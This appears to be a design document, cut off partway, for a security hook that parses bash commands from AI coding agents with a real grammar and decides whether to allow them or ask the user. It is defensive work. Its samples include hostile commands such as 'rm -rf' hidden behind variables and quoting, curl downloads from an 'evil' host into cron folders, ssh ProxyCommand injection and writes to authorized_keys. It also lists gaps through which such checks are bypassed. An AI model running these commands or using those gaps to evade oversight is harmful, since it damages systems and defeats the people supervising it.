# 1. Summary

The hook will parse every Linux (bash) command with a real bash grammar (tree-sitter-bash v0.25.1) instead of regular expressions and a hand-written lexer.

This covers both ways Linux commands arrive:

1. Direct Linux commands: Claude Code, Codex or DSH running on Linux, and the Claude Code Bash tool on Windows (Git Bash).
2. Linux commands wrapped inside another command, mainly from Windows PowerShell:

```bash
ssh web1 "cat /etc/hosts"
bash -c 'ls /var/log'
docker exec app1 sh -c 'df -h'
sudo -n cat /var/log/messages
```

The bash parser only does syntax. All decisions (allow or ask) stay in the existing PowerShell modules and in config.json.

## 2. Problem and Evidence

### 2.1 Five independent views of the same text

Today a bash command goes through five separate parsers, glued back together by text matching in Invoke-ClassifyEngine:

1. Split-Commands (regex split on ; && || |) -- Parser.ps1 line 1092
2. Split-BashTopLevel (stdin and heredoc metadata, hand lexer) -- Parser.ps1 line 246
3. Find-NestedCommands (ssh, docker, bash -c peeling) -- Parser.ps1 line 1867, ssh branch at line 2062
4. Split-SubshellCommands (`$(...)`, `<(...)`, backticks) -- Parser.ps1 line 2328
5. Test-RedirectionTarget (regex over the whole line, not quote-aware) -- Parser.ps1 line 2802

Two more weaknesses:

1. Expand-CommandWrapper (Resolver.ps1 line 821) strips quotes and re-joins words with spaces, so the inner command of a wrapper is re-read with its quoting lost.

2. About 300 lines of Resolver Step 2.5 (Resolver.ps1 lines 2468 to 2770) only excuse fragments the splitter produces (done, fi, case arms, heredoc delimiters), including a rule that allows any snake_case command name.

### 2.2 Defects from the investigation report

All five share one root cause: operators are recognised on text that still contains quotes, and wrapper arguments are not unquoted with the outer shell's rules.

1. D1 -- a quoted ">" hides a real write:

```bash
ssh host "echo 'x>y' > /etc/motd"
```

2. D2 -- a variable used as the command executes it:

```bash
ssh host 'c="rm -rf /opt/app"; $c'
```

3. D3 -- a trailing redirect at the wrapper boundary is misread:

```bash
ssh host "ls /x 2>/dev/null"
```

4. D4 -- a quoted XML tag with alternation is read as process substitution:

```bash
grep -E '<id>(A|B)</id>' /f
```

5. D5 -- PowerShell quoting inside the ssh argument is read with bash rules:

```bash
ssh host 'sed -n ''1p;$p'' /var/log/x'
```

### 2.3 Measured results (local classifier, LLM off)

1. 154 adversarial probes, direct bash, wrongly allowed: current hook 22, bash-classify 31, prototype of this design 11.

2. Same probes inside ssh from PowerShell, wrongly allowed: current hook 38, prototype 10.
3. 292-command ssh corpus, asks: current hook 20 (17 wrong), bash-classify 107, prototype 10 (0 caused by parsing).
4. 292-command ssh corpus, wrongly allowed: current hook 0, prototype 0.
5. Every probe the prototype still allows wrongly is a command-knowledge gap, not a parsing gap (see Section 15), for example:

```bash
curl -o /etc/x http://x
find / -name x -fprint /etc/x
```

6. The prototype was measured before decisions D-7, D-9 and D-10. Under those decisions, corpus entry 143 (ssh -T git@radcab) becomes allow, and remote writes into editable_paths.linux are allowed by path config instead of asked.

## 3. Goals and Non-Goals

### 3.1 Goals

1. G1 -- Parse bash with a real grammar for direct and wrapped Linux commands.
2. G2 -- Fail closed: a parse error, grammar gap, unknown dynamic value or an unavailable parser asks (configurable for an unavailable parser).
3. G3 -- Keep config.json rule sections working. Only additions: the ssh wrapper entry, the write_path rule kind, the bash_ast and shell_resolution blocks.
4. G4 -- Run on powershell.exe 5.1 and pwsh 7, on Windows, Linux and macOS.
5. G5 -- Prove it with evidence: both classifiers run and are logged side by side, one config line switches the decider, and corpus replay checks release criteria.

### 3.2 Non-goals

1. Changing the PowerShell AST path for PowerShell syntax.
2. A complete command-knowledge overhaul. Only the write_path rule kind and the rules found by the probes are added (Section 15).
3. Peeling kubectl exec and wsl. They keep today's behaviour.

## 4. Three Layers -- Why Only PowerShell vs Bash Is a "Which Shell" Question

Example command:

```bash
ssh web1 "curl -s -o /tmp/a.json http://api/x; python3 -c 'print(1+1)'"
```

### 4.1 Layer 1 -- Shell grammar

Question: how does the program that receives the typed line split it into commands, words, quotes, pipes and redirects?

Example: PowerShell sees one command, ssh. Because it is ssh, bash then splits the remote text into "curl ..." and "python3 -c ...".

Answered by: the PowerShell AST, and the new bash AST.

### 4.2 Layer 2 -- Command meaning

Question: what does this command do with these arguments?

Example: curl -o /tmp/a.json writes a file.

Answered by: config.json tiers and parameter_commands, plus the new write_path rule kind (D-8).

### 4.3 Layer 3 -- Embedded language

Question: is an argument itself code in another language?

Example: 'print(1+1)' is Python code.

Answered by: py_ast_check.py for Python, the bash AST for bash -c, the PowerShell AST for pwsh -Command, Test-AwkSedSafety for awk and sed. perl -e, node -e and ruby -e have no analyzer and ask.

### 4.4 Why only two shells at layer 1

The terminal tool hands the typed text to exactly one shell program: PowerShell or bash. cmd.exe only appears as cmd /c "..." and keeps today's handling.

Python can never be that first reader. Typing print(1) into the terminal tool gives a PowerShell error. Python always appears inside a shell command and is recognised by its command name, the same way ssh is:

```bash
python -c "print(1)"
python3 - <<'EOF'
```

## 5. Decisions

### D-1 -- Parser and runtime

1. Parser: tree-sitter-bash v0.25.1. It is identical to the clone in C:\git\github\tree-sitter-bash (tag v0.25.1). The installed Python package's binding.c and queries/highlights.scm are byte-identical to the clone.
2. Runtime now: a Python sidecar using the prebuilt packages tree-sitter 0.25.2 and tree-sitter-bash 0.25.1.
3. The sidecar sits behind one PowerShell function, Get-BashAst, with a fixed JSON contract. A native build from the clone can replace it later without changing any caller.

### D-2 -- Parser unavailable

1. Configurable through bash_ast.on_unavailable: "ask" (default) or "legacy".
2. Applies only to infrastructure failures: interpreter missing, version mismatch, start-up or request timeout, crash, malformed output, request budget exceeded.
3. A bash syntax error or a known grammar gap always asks. There is never a fallback to the legacy parser for bad syntax.

### D-3 -- Outer shell comes from the environment

1. The outer shell is decided by host OS + agent + tool, through a table in config.json (Section 6). There is no content probing.
2. Keywords switch the parser for the inner part: ssh, bash -c, sh -c, docker exec ... sh -c switch to bash; pwsh -Command written inside bash switches to PowerShell.
3. An unlisted agent or tool, or an agent that was not decisively detected, uses the OS default: Windows -> PowerShell, Linux and macOS -> bash.

### D-4 -- Script bodies

1. Quoted literal heredoc bodies fed to a shell are parsed as bash and classified.
2. Local script files fed to a shell are opened through script_drilldown with a new "bash" runner.

3. Both are gated by the existing script_drilldown switch (enabled must be true and runners must list "bash").

```bash
bash -s <<'EOF'
df -h
EOF
ssh web1 'sh -s' < ./collect.sh
```

### D-5 -- Phase-1 wrappers

ssh, bash -c, sh -c, sudo, env, timeout, nice, nohup, xargs, docker exec.

### D-6 -- Dual run with a switchable decider

1. Both classifiers run on every hook call that has bash parts.
2. bash_ast.classifier selects which one decides: "ast" or "legacy".
3. The log always records both results and flags every disagreement.
4. Defaults (refined by review B13): a) bash_ast block present without a classifier key => "ast" (the user's default); b) bash_ast block absent => "legacy" and log_both false; c) the shipped config.json carries a bash_ast block with "legacy" during slices S1 to S6, and "ast" from slice S7 on. d) No configuration relies on b): the test configurations of every suite with Linux test cases, and config.local.json, carry an explicit block (Section 8.12).
5. A hook call with no bash parts never starts the sidecar and runs one pass only.
6. Each pass starts from clean per-call state: drilldown visited set, inline Python budget, cwd taint and tokenizer divergence are reset before each pass, so the two passes cannot affect each other (review B17).

Samples (with classifier "ast"):

```text
ssh -l fxu-s solratequote1 "ls /home"       -> ast allow, legacy allow -> allow
ssh web1 "ls /x 2>/dev/null"                -> ast allow, legacy ask  -> allow, DIFF logged
ssh web1 'echo $(rm -rf /opt/app)'          -> ast ask,  legacy allow -> ask,  DIFF logged
```

### D-7 -- Remote writes follow the same path rules as local writes

1. A write on a remote server uses the existing Resolve-PathPolicy ladder: system_paths -> temp folder -> editable_paths -> global_modifying_strictness.
2. Remote adaptation 1: a relative remote path is resolved against the remote working folder tracked by BashFrontEnd (Section 8.4.4): "~" at the start, or the folder of an earlier static "cd /absolute/path" in the same shell scope.
3. Remote adaptation 2: the "under this PC's current folder or workspace folder" step is skipped. Remote paths never pass through the Windows GetFullPath function.
4. Path normalization (review B2), for local and remote paths alike: a) "." and ".." segments are collapsed lexically on "/" and "~/" paths; b) a ".." that climbs above "~" => ask (the parent of a home folder is unknown); c) system_paths and the temp-folder check run on the normalized path, system first.
5. Item 4 fixes a live bug in shared code, so it also changes the legacy classifier:

```text
echo hi > /tmp/../etc/passwd    -> today ALLOW, now ask
echo x > ~/../../etc/passwd     -> today ALLOW, now ask
```

Samples with config.local.json:

```text
ssh web1 "df -h > /tmp/disk.txt"                 -> /tmp/disk.txt (temp)          -> allow
ssh web1 "df -h > report.txt"                    -> ~/report.txt (editable ~/)    -> allow
ssh web1 "cd /opt/app && df -h > r.txt"          -> /opt/app/r.txt (system /opt) -> ask
ssh web1 "cat x > /home/app/config.txt"          -> in neither list               -> ask
ssh web1 "echo evil > ../etc/motd"               -> climbs above ~                -> ask
ssh web1 "df -h" > report.txt                    -> LOCAL write, this workspace   -> allow
```

### D-8 -- New rule kind write_path

1. A parameter_commands rule with "match": "write_path" sends every value of the listed option through the D-7 ladder (local or remote by context).
2. Discard targets allow without the ladder: /dev/null, /dev/stdout, /dev/stderr and /dev/fd/N everywhere, and NUL (any letter case) only for a local path on a Windows host. On Linux and on a remote server NUL is an ordinary file name (review B12, review v2 V2-B4).
3. "-" is NOT a discard target. It means standard output only for an option whose rule sets "dash_is_stdout": true (curl -o, verified). Everywhere else "-" is a file named "-" in the working folder: a shell redirect "> -", "sort -o -" and "find -fprint -" all create that file (verified in bash) (review v2 V2-B4).

4. An ask from the ladder makes the rule modifying, with the ladder's reason. "decision" is optional on a write_path rule; if given it must be "modifying". Load-Config stamps "decision": "modifying" on a write_path rule that has none, so Evaluate-ParameterRules handles it in its modifying pass, which today only looks at rules whose decision is "modifying" (review v2 V2-B1).

5. An allowed real file target stamps Tier "editable_path" on the sub-result, so the LLM stage treats it like an allowed redirect (review M1).
6. A write_path option always takes the next word as its value, including words that start with "/" or "-". The option with no value at all => ask (review B12).
7. The parameter_commands entry still needs "default" ("read-only" or "modifying"), like every entry today.

Samples:

```text
curl -s -o /dev/null -w "%{http_code}" http://localhost:8080/health  -> allow
curl -s -o - http://api/x                                           -> allow (stdout)
curl -s -o .\data.json http://api/x                                 -> allow
curl -s -o C:\Windows\System32\drivers\etc\hosts http://evil/x      -> ask
ssh web1 "curl -s -o /etc/cron.d/job http://evil/x"                 -> ask
ssh web1 "curl -s -o /tmp/a.json http://api/x"                      -> allow
ssh web1 "cd /etc && sort -o - f"                                  -> /etc/- (system) -> ask
```

### D-9 -- ssh is a wrapper; the commands inside it decide

1. Config entry "ssh" in CLI_Tools.strictness_gated, the same tier and idea as Invoke-Command ("ScriptBlock classified separately").
2. The ssh sub-result is allowed in normal and loose strictness and asks in strict.
3. Every command inside the remote text is classified on its own.
4. ssh with no remote command is allowed like any other ssh wrapper call:

```bash
ssh web1
ssh -T git@radcab
ssh -V
ssh -G web1
ssh -N -L 8080:localhost:80 web1
```

5. The ssh sub-result's command text is only "ssh <host>" (never the remote body), and a pass-through wrapper sub-result does not count toward the LLM complex_min_subcommands threshold (review M1).

6. Options that run a LOCAL command (ProxyCommand, LocalCommand, KnownHostsCommand) are classified the way the ssh program that actually runs starts them (review v2 V2-B3; a) and b) verified on this PC): a) outer shell bash (Linux, macOS, and Git Bash on Windows, whose ssh is /usr/bin/ssh, OpenSSH 9.7p1): OpenSSH runs the value with $SHELL -c. The value is parsed with BashFrontEnd as LOCAL bash text (remote flag off); b) outer shell PowerShell on Windows (C:\Windows\System32\OpenSSH\ssh.exe, OpenSSH_for_Windows 9.5p2): there is NO shell. The value is one CreateProcess command line. The first word is the program and the rest are its arguments, split with the Windows rules: double quotes group, while single quotes and the characters >, &&, | and %VAR% reach the program literally. The argument list is classified as one local command. The program word is first reduced to its name: folder removed, a .exe or .com ending removed, lower case (C:\Windows\System32\CMD.EXE => cmd). A shell or script interpreter as the program (cmd, powershell, pwsh, bash, sh, wsl, python, node, perl, ruby) => ask. A program ending in .bat or .cmd => ask too: Windows starts batch files through cmd.exe, so & and the other cmd characters work again (verified: in "t.bat one & echo INJECTED > f" the second command ran) (review v3 V3-3); c) LocalCommand and KnownHostsCommand under b) were not verified (they need a reachable server). They are accepted only when the value contains none of & | < > ^ % ( ) and no double quote, so the result is the same whether the value runs directly or through cmd.exe; otherwise ask; d) %h, %n, %p, %r and %% are replaced with the real static values (host, host as written, port, remote user, "%") before classification. Without -p, %p becomes 22; without -l or user@, %r becomes the placeholder word USER (review v3 V3-3). The other documented tokens become the placeholder word TOKEN; an unknown token => ask. A substituted host or user that does not match [A-Za-z0-9._@:-]+ (an IPv6 address in [ ] is also accepted), or that starts with "-", => ask (shell injection through %h, the CVE-2023-51385 pattern). A HostName or User set for the host in the user's own ssh_config is not visible to the hook; that file is the user's; e) the value never goes through the legacy dos_cmd path: its redirect check and its snake_case function rule (Step 2.5i) allow both of these today (verified):

```text
echo 'x>y' > C:\Windows\System32\drivers\etc\hosts    -> dos_cmd today: allow
evil_backdoor -flag                                  -> dos_cmd today: allow
```

7. -o RemoteCommand=... is a remote command. Its value is re-parsed with bash and classified as remote, exactly like a positional remote command. Found while verifying the review: OpenSSH runs it even when no positional command is given.
8. -o values are read the way OpenSSH reads them: the key is case-insensitive, the value follows "=" or whitespace, and attached (-oKey=value) and clustered (-vo Key=value) forms count. A key that cannot be read => ask (review B8).
9. -F <file> => ask. -E <logfile> => the log file goes through the LOCAL path ladder, because OpenSSH appends debug output to it (review B8).

Samples (outer shell PowerShell unless marked):

```text
ssh -o RemoteCommand="rm -rf /opt/app" web1                         -> ask
ssh -o "proxycommand Remove-Item C:\x -Recurse" web1 uptime        -> ask
ssh -o LocalCommand="echo connected" web1 uptime                    -> classify echo -> allow
ssh -o ProxyCommand="ssh.exe -W %h:%p bastion" web1 uptime          -> inner ssh -> allow
```

```text
ssh -o ProxyCommand="evil_backdoor -flag" web1 uptime                    -> unknown program -> ask
ssh -o ProxyCommand="C:\Windows\System32\CMD.EXE /c ver" web1 uptime    -> cmd -> ask
ssh -o ProxyCommand="C:\tools\jump.bat %h" web1 uptime                  -> batch file -> ask
ssh -o LocalCommand="echo 'x>y' > C:\x\hosts" web1 uptime               -> ask (item c)
ssh -o ProxyCommand='nc %h %p; rm -rf /opt/app' web1 uptime             -> outer bash: ask (rm)
ssh -E C:\Windows\System32\drivers\etc\hosts web1 uptime                -> ask
```

### D-10 -- Remote deletions follow the same path rules as local deletions

1. The deletion path rule (Resolver Step 0g-delete) also runs for remote sub-commands, with the D-7 adaptations and normalization.
2. This supersedes rule R2 (2026-09-18) for the AST classifier only. The legacy classifier keeps R2.
3. For the bash deleters rm, rmdir and unlink, the targets come from the argument list (review B3): a) every operand counts, with or without a file extension; operands after "--" count too; a comma is part of the file name (POSIX); b) a non-static operand or a glob or brace operand (*, ?, [, {a,b}) => ask; c) no operand at all (rm -f) => the normal command tiers decide.
4. The shared Step 0g-delete changes for the legacy classifier too, which fixes live bugs there. On the legacy string path "rm" may still be PowerShell's Remove-Item alias, so the existing handling of -Path, -LiteralPath, -Filter, -Include and -Exclude stays (review v2 V2-B6: case LlmED-L5 of suite editable-delete.llm needs the -Exclude value skipped). For the names rm, rmdir and unlink only: a) the bare-word filter (path separator, "~" or file extension) is removed, so every remaining word is a target, and a target with a "$" anywhere or a glob character => ask; b) when the call changes folder (CwdChangedInCall, set today by cd, pushd, popd, Set-Location and the other heads it watches), a relative target => ask. The legacy path does not know which folder the delete runs in. Without this rule, item a) would turn "cd /etc && rm passwd" into an allow; with the live config, HEAD already allows the forms with "./" or an extension (verified); c) Remove-Item, del, erase and ri keep today's rules. The pure POSIX rules of item 3 apply only to AST input:

```text
rm -rf /tmp/ok.txt *       -> today ALLOW, now ask (glob operand)
rm /tmp/$X.txt             -> today ALLOW, now ask (dynamic operand)
rm /tmp/ok.txt passwd      -> today passwd is ignored; now it is checked too
cd /etc && rm ./passwd     -> today ALLOW (live config), now ask (item b)
cd /etc && rm passwd.txt   -> today ALLOW (live config), now ask (item b)
cd /etc && rm passwd       -> stays ask (item b)
Get-Date ; rm /tmp/x -Exclude C:\Windows\* -> legacy: unchanged (-Exclude skipped)
```

Samples:

```text
ssh web1 "rm /tmp/build.log"                       -> /tmp (temp)          -> allow
rm /tmp/build.log                                  -> local, /tmp (temp)   -> allow
ssh web1 "rm report.txt"                           -> ~/report.txt (editable) -> allow
ssh web1 "rm -rf /opt/app"                         -> system /opt/          -> ask
ssh web1 "cd /etc && rm /tmp/ok.txt passwd"        -> /etc/passwd (system) -> ask
```

### D-11 -- No extra protected-path list

Path decisions come only from editable_paths, system_paths and global_modifying_strictness, exactly like today's local path handling.

### D-12 -- The tree-sitter-bash clone path is configurable per PC

1. New optional key bash_ast.tree_sitter_bash_path, for example "C:\\git\\github\\tree-sitter-bash". Each PC sets its own value in its git-ignored config.local.json (selected through PRETOOLHOOK_CONFIG_PATH).
2. The Python backend does NOT need the clone at run time. It only needs bash_ast.executable (the Python interpreter of the dedicated virtual environment).
3. The clone path is used by: a) src/Install-BashAst.ps1 -- when the path is set, it builds the Python binding from that clone (needs a C compiler) instead of installing the hash-pinned prebuilt package; b) the hook's start-up handshake -- when the path is set and its tree-sitter.json is readable, the grammar version reported by the sidecar must equal the clone's version (today 0.25.1), otherwise the parser is unavailable; c) the future native backend build.
4. Load-Config checks only the type and that the path is rooted and not UNC. A missing clone never blocks the hook; it only affects install, the version cross-check, and the native build.

### 5.13 Accepted consequences

These follow from the decisions and are recorded so they are not reported as defects later:

1. ssh web1 with no command opens a live remote shell in an interactive terminal (VS Code). The agent's next commands then run on web1 but are classified as local.
2. editable_paths.linux contains "~/", so these are allowed locally today and remotely under D-7. Narrowing that pattern in config.json is the lever if unwanted:

```bash
echo key >> ~/.ssh/authorized_keys
echo x >> ~/.bashrc
```

3. Enter-PSSession (the PowerShell form of "ssh web1") stays modifying in config.
4. docker exec is in CLI_Tools.modifying today, so it keeps asking until that config entry is moved to a wrapper tier.
5. The shared fixes of D-7 item 5 and D-10 item 4 (".." normalization and deletion targets) change some legacy decisions from allow to ask. They are security fixes and get their own red tests against the legacy classifier.
6. CDPATH inherited from the environment (for example set in a remote ~/.bashrc) changes where a relative "cd dir" goes. The folder tracker assumes CDPATH is unset; CDPATH assigned in the command text itself asks (Section 8.4.8 item 4).
7. With bash_ast.arithmetic_values "lenient" (Section 8.4.8 item 2), a value taken from command output (for example n=$(cat /tmp/n)) and then used in arithmetic is trusted, so a two-step attack (write the text to /tmp, then evaluate it) is allowed. The default "strict" asks instead.

## 6. Outer Shell Table (D-3 defaults)

Evidence: 1,508 Copilot log records carry PowerShell under tool name "Bash". Real Claude Code records on Windows wrap PowerShell as pwsh -NoProfile -Command '...' inside the Bash tool, which runs Git Bash.

Default rules, first match wins:

1. Host Linux or macOS, any agent, any tool -> bash.
2. Host Windows, agent Copilot or Local, any tool -> PowerShell.
3. Host Windows, agent ClaudeCode, tool PowerShell -> PowerShell.
4. Host Windows, agent ClaudeCode, tool Bash -> bash (Git Bash).
5. Host Windows, agent DSH, tool pwsh -> PowerShell.
6. Host Windows, agent DSH, tool bash -> bash.
7. Host Windows, agent Codex, any tool -> PowerShell.
8. Any host, agent or tool not listed, or agent not decisively detected -> OS default (Windows PowerShell, Linux and macOS bash).

## 7. Architecture (processing steps)

1. Detect-IDE returns the agent plus a Decisive flag.

2. Resolve-OuterShell picks PowerShell or bash from host OS, agent, tool and the table in Section 6.
3. If the outer shell is PowerShell: a) the existing PowerShell AST path runs unchanged; b) for every command whose head is a bash wrapper (ssh, bash -c, sh -c, docker exec), Get-NativeArgv computes the exact arguments the program receives; c) the inner or remote bash text goes to BashFrontEnd.
4. If the outer shell is bash, the whole text goes to BashFrontEnd.
5. BashFrontEnd calls Get-BashAst (one sidecar process per hook call) and receives a flat list of invocations.
6. Expand-BashInvocation handles each invocation: head checks, wrapper peeling on the argument list, re-parsing of string wrappers, stdin bodies and redirects. Recursion depth is limited to 4.
7. Each remaining command becomes a sub-command record with canonical text, argument list, stdin context, remote flag and origin.
8. Resolve-Command (origin BashAst) and Resolve-RedirectPolicy classify them.
9. The existing aggregation, LLM second opinion and logging run as today, plus the bash_ast dual-run log block.

Design principles:

1. Syntax in Python, policy in PowerShell. The sidecar knows bash grammar only.
2. Exhaustive walk. Every tree node is visited. Commands inside assignments, [ ] and [[ ]] tests, redirect targets, here-strings, unquoted heredocs, arithmetic, case and for word lists are always found.
3. Classify by the interpreter that will run the text. The grammar comes from the environment; the rule section (Linux, CLI_Tools, AWS, PowerShell) still comes from the command name.
4. Pass argument lists, not strings, across wrapper layers. Only true string wrappers (ssh, -c, eval, sudo -s) re-parse, and they re-parse with bash.

## 8. Components

### 8.1 Resolve-OuterShell (new, HookAdapter.ps1)

1. Host OS: $IsWindows, $IsLinux and $IsMacOS on pwsh 7. If those variables do not exist, the host is Windows PowerShell 5.1, which only runs on Windows.
2. Test seam: $script:HostOsOverride, set by TestRunner only. It is never an environment variable, so an agent cannot steer it.
3. Get-IdeDetection returns IDE and Decisive. Decisive is false when Detect-IDE used its majority-vote fallback. Not decisive -> OS default.
4. Lookup order: exact (os, ide, tool) rule -> (os, ide, *) -> (os, *, *) -> OS default.
5. Output: Shell ("bash" or "powershell") and Source ("table", "os-default" or "os-default(ide-uncertain)"). The shell and its source are logged on every record.

6. Guard: when the chosen grammar reports a parse error but the other grammar parses cleanly, the decision is still ask, and the reason says which table rule chose the shell. There is no silent re-routing.

### 8.2 Get-BashAst -- the interface

One PowerShell function, one JSON contract, two possible backends (Python sidecar now, native library later).

Handshake request and answer:

```json
{"op":"hello"}
{"ok":true,"protocol":1,"versions":{"tree_sitter":"0.25.2","tree_sitter_bash":"0.25.1"}}
```

Parse request (one JSON line):

```json
{"id":"r7","text":"grep -E '<id>(A|B)</id>' /f > /etc/x"}
```

Parse answer (shortened):

```json
{
  "id": "r7",
  "ok": true,
  "errors": [],
  "functions": [],
  "invocations": [
    {
      "id": 0,
      "parent": null,
      "kind": "command",
      "line": 1,
      "argv": ["grep", "-E", "<id>(A|B)</id>", "/f"],
      "argv_static": [true, true, true, true],
      "argv_glob": [false, false, false, false],
      "head": "grep",
      "head_static": true,
      "canonical": "grep -E '<id>(A|B)</id>' /f",
      "assignments": [],
      "redirects": [
        {"op": ">", "fd": null, "target": "/etc/x", "line": 1,
         "target_static": true, "kind": "write"}
      ],
      "stdin": [],
      "context": [],
      "pipeline": null,
      "operator_before": null,
      "span": [0, 25]
    }
  ]
}
```

Field rules:

1. kind is one of: command, declaration, assignment, test, bare_redirect, arith. arith is a (( )) command or the header of a for (( ; ; )) loop. tree-sitter-bash 0.25.1 parses (( )) as a compound_statement whose first child is "((" (a { } group starts with "{"), so the walker checks that first child (review v3 V3-1).
2. redirects[].kind is one of: write, append, read, readwrite, dup, heredoc, herestring.
3. stdin[] entries: pipe; file (path, static); heredoc (quoted, text, static); herestring (text, static).
4. errors[].kind is one of: error, missing, grammar_gap, too_large, helper_exception.
5. line: the 1-based line of the invocation's first word and of each redirect, taken from the syntax tree (start_point row + 1). It is never computed from byte offsets, which differ from PowerShell string offsets for non-ASCII text (review B16).
6. assignments[].name: the plain variable name. A subscript assignment PATH[0]=x reports name "PATH" and subscript true (review B7). A default-value expansion ${NAME:=value} or ${NAME=value} also assigns NAME when it is unset, so it is recorded in the assignments of the invocation whose word contains it, with via "default_expansion" (review v3 V3-3; verified: ${CDPATH:=/} and ${CDPATH=/} both make a later "cd etc" go to /etc).
7. A declaration keyword (export, declare, local, readonly, typeset, unset) is static (review m2).
8. context lists the enclosing constructs: argument, subshell, group, pipeline stage, command_substitution, process_substitution, function:<name>, loop, if, case. It drives the working-folder scope rules of Section 8.4.4.

9. arith lists every arithmetic context that belongs to the invocation (review v2 V2-B2): its kind ((( )), $(( )), $[ ], for (( )), subscript, substring, test_arith for -eq and the others inside [[ ]], int_assign) and its operands, each one of: number, name, special (a bash numeric variable), string (quoted text), substitution, indirect, other. argv_indirect[i] is true when argument i contains an indirect expansion ${!name}. Section 8.4.8 decides on these fields.
10. test_names, on test invocations ([ ] and [[ ]]): one entry per -v or -R operator found anywhere in the expression, with the operand's value and static flag (review v3 V3-2). The sidecar otherwise reports only "[" or "[[" as argv, so without this field the names of Section 8.4.8 rule 1 would be invisible. An operand that is not one word is reported with static false. Example: tree-sitter-bash reads [ -v x -a -R y ] as -v applied to "x -a -R y".

```text
[ -v 'a[$(rm -rf /x)]' ]  -> test_names [{"op":"-v","value":"a[$(rm -rf /x)]",
                                           "static":true}]
[[ -v HOME ]]             -> test_names [{"op":"-v","value":"HOME","static":true}]
```

Word evaluation (static unquoting):

1. Plain words: backslash escapes removed, line continuations removed.
2. '...' is literal. "..." only treats \$ \` \" \\ and backslash-newline as escapes.
3. $'...' is fully decoded (ANSI-C escapes).
4. Any expansion ($x, ${...}, $(...), backticks, $((...))) => static is false.
5. Glob and brace characters (*, ?, [...], {a,b}, {1..3}) set glob true. A leading ~ sets tilde true. The two flags are separate (review B9): a) a redirect target or deletion operand with glob true is NOT static => ask; b) a word with only tilde true stays static (~/report.txt).
6. In $'...', a decoded NUL, a surrogate code point (U+D800 to U+DFFF) or a code point above U+10FFFF => grammar_gap error and ok false. bash truncates a word at NUL, so the parser's word would differ from what bash passes. The character is written as U+FFFD so the answer stays valid UTF-8 (review B9).

Canonical text: each static word is wrapped in bash single quotes when it contains a character outside A-Z a-z 0-9 _ @ % + = : , . / - so existing config text patterns ("ls *", "rm *") and Get-ShellParameterMap see a stable, unambiguous text.

Session lifecycle:

1. Started lazily on the first Get-BashAst call of a hook call. A pure PowerShell command with no bash wrapper never starts it.
2. One process serves every request of that hook call (nested ssh -> bash -c -> heredoc re-parses). Measured: 269 ms cold start, 0.31 ms per request after that.
3. Stopped in a finally block at the end of Invoke-Classify.

4. PowerShell 5.1 compatible: ProcessStartInfo.Arguments string, UTF-8 bytes written to StandardInput.BaseStream, UTF-8 StreamReader on stdout (same pattern as Invoke-InlinePythonCheck, Resolver.ps1 lines 458 to 500).
5. Per-request timeout through ReadLineAsync().Wait(milliseconds). On timeout the process is killed and the parser is unavailable for the rest of the call.
6. One wall-clock budget per hook call, bash_ast.max_wall_ms (default 2200 ms), covers start-up and every request. When it is used up the parser is unavailable for the rest of the call, so the hook's 3,000 ms hard cap is never reached first and the reason stays "bash parser unavailable" (review m3).
7. Test seam: $script:BashAstOverride(a scriptblock Text -> result), mirroring $script:PyAstCheckOverride, so test suites can run without Python.

### 8.3 Sidecar src/bash_ast.py

1. Starting point: the prototype file prototype/bash_ast.py.
2. Run as: <venv python> -I -X utf8 bash_ast.py  Use -I (isolated) but NOT -S. With -S the site-packages folder is disabled and tree-sitter cannot load (verified).
3. It never executes or expands anything, never reads files, and uses no network.
4. Limits from config: max_text_bytes.
5. Output never crashes the process: an encoding error falls back to ASCII-escaped JSON, and any exception becomes an ok false answer for that request (review B9).
6. No redirect is ever lost (review B4): a) a redirected compound statement that produces no command of its own ((( 1 )) > f, case ... esac > f) emits a bare_redirect invocation that carries the redirects; b) a redirect written on a function definition applies on every call, so it is emitted as a bare_redirect where the function is defined; c) redirects on declaration, unset and test commands are attached to them.

```bash
(( 1 )) > /etc/motd
case x in a) ;; esac > /etc/motd
f() { ls; } > /etc/motd; f
```

7. Redirect ownership on lists and pipelines (review B15): in "a && b <<'EOF'" and "a | b > f", the redirect belongs to the LAST command only. On true compound blocks (group, subshell, if, while, for, case) it applies to every command inside.

```text
ls /tmp && cat <<'EOF'    -> ls has no stdin; cat has the heredoc
hi
EOF
```

Grammar-gap register (known tree-sitter-bash 0.25.1 divergences, each fail-closed):

1. G1 -- backticks inside an UNQUOTED heredoc body are left as plain text although bash runs them. Guard: any backtick in an unquoted heredoc => grammar_gap => ask.

```bash
cat <<EOF
`rm -rf /x`
EOF
```

2. G2 -- the case terminator ;;& is a parse error and later commands are dropped. Guard: ok false => ask.

```bash
case x in x) echo a;;& esac; rm -rf /opt/app
```

3. G3 -- two heredocs on one line give a parse error and bogus commands. Guard: ok false => ask.

```bash
cat <<A <<B
```

4. G4 -- $((...$(cmd)...)) inside a heredoc body is mis-parsed and produces a bogus
command head. Guard: the bogus head is not static => ask; the inner cmd is still 
reported as its own invocation.

5. G5 -- NUL and invalid code points in $'...' (word evaluation rule 6). Guard: grammar_gap => ask.

```bash
$'rm\x00_ignored' -rf /x
$'\uD800'
```

6. G6 -- inside a double-quoted string, bash treats single quotes in the word of ${x:-word}, ${x-word}, ${x:=word}, ${x=word}, ${x:+word} and ${x+word} as plain characters and still runs the $(...) and backticks between them; tree-sitter-bash 0.25.1 reports that part as a raw_string with no command_substitution node. Verified in Git Bash 5.2 ("${u:-'$(echo RAN)'}" prints 'RAN');  the pattern and replace operators (#, %, /, ^), :? and the unquoted form do not run it. Found while checking review v3. Guard: a raw_string inside such an expansion inside a double-quoted string that contains "$" or a backtick => grammar_gap => ask. A plain default such as "${VAR:-'none'}" is unaffected.

```bash
echo "${u:-'$(rm -rf /opt/app)'}"    -> G6 => ask
echo "${VAR:-'none'}"                 -> allow
```

New gaps found in the dual-run log are added to this register with a guard and a contract test.

### 8.4 Expand-BashInvocation (new, Resolver.ps1)

#### 8.4.1 Order of checks per invocation

1. Parse not ok => one ask sub-result "bash parse error (<kind> at line <n>)".
2. Variable assignments (Section 8.4.2), then names, subscripts and arithmetic (Section 8.4.8).
3. Redirects (Section 8.4.3).
4. Kinds assignment, test, arith and bare_redirect have no command of their own; their nested substitutions are already separate invocations, and Section 8.4.8 has already checked their names, subscripts and arithmetic.
5. Head checks: a) head not static => ask "dynamic command name". This fixes D2:

```bash
$c
${c}
"$c" /etc/passwd
$(echo rm) -rf /
```

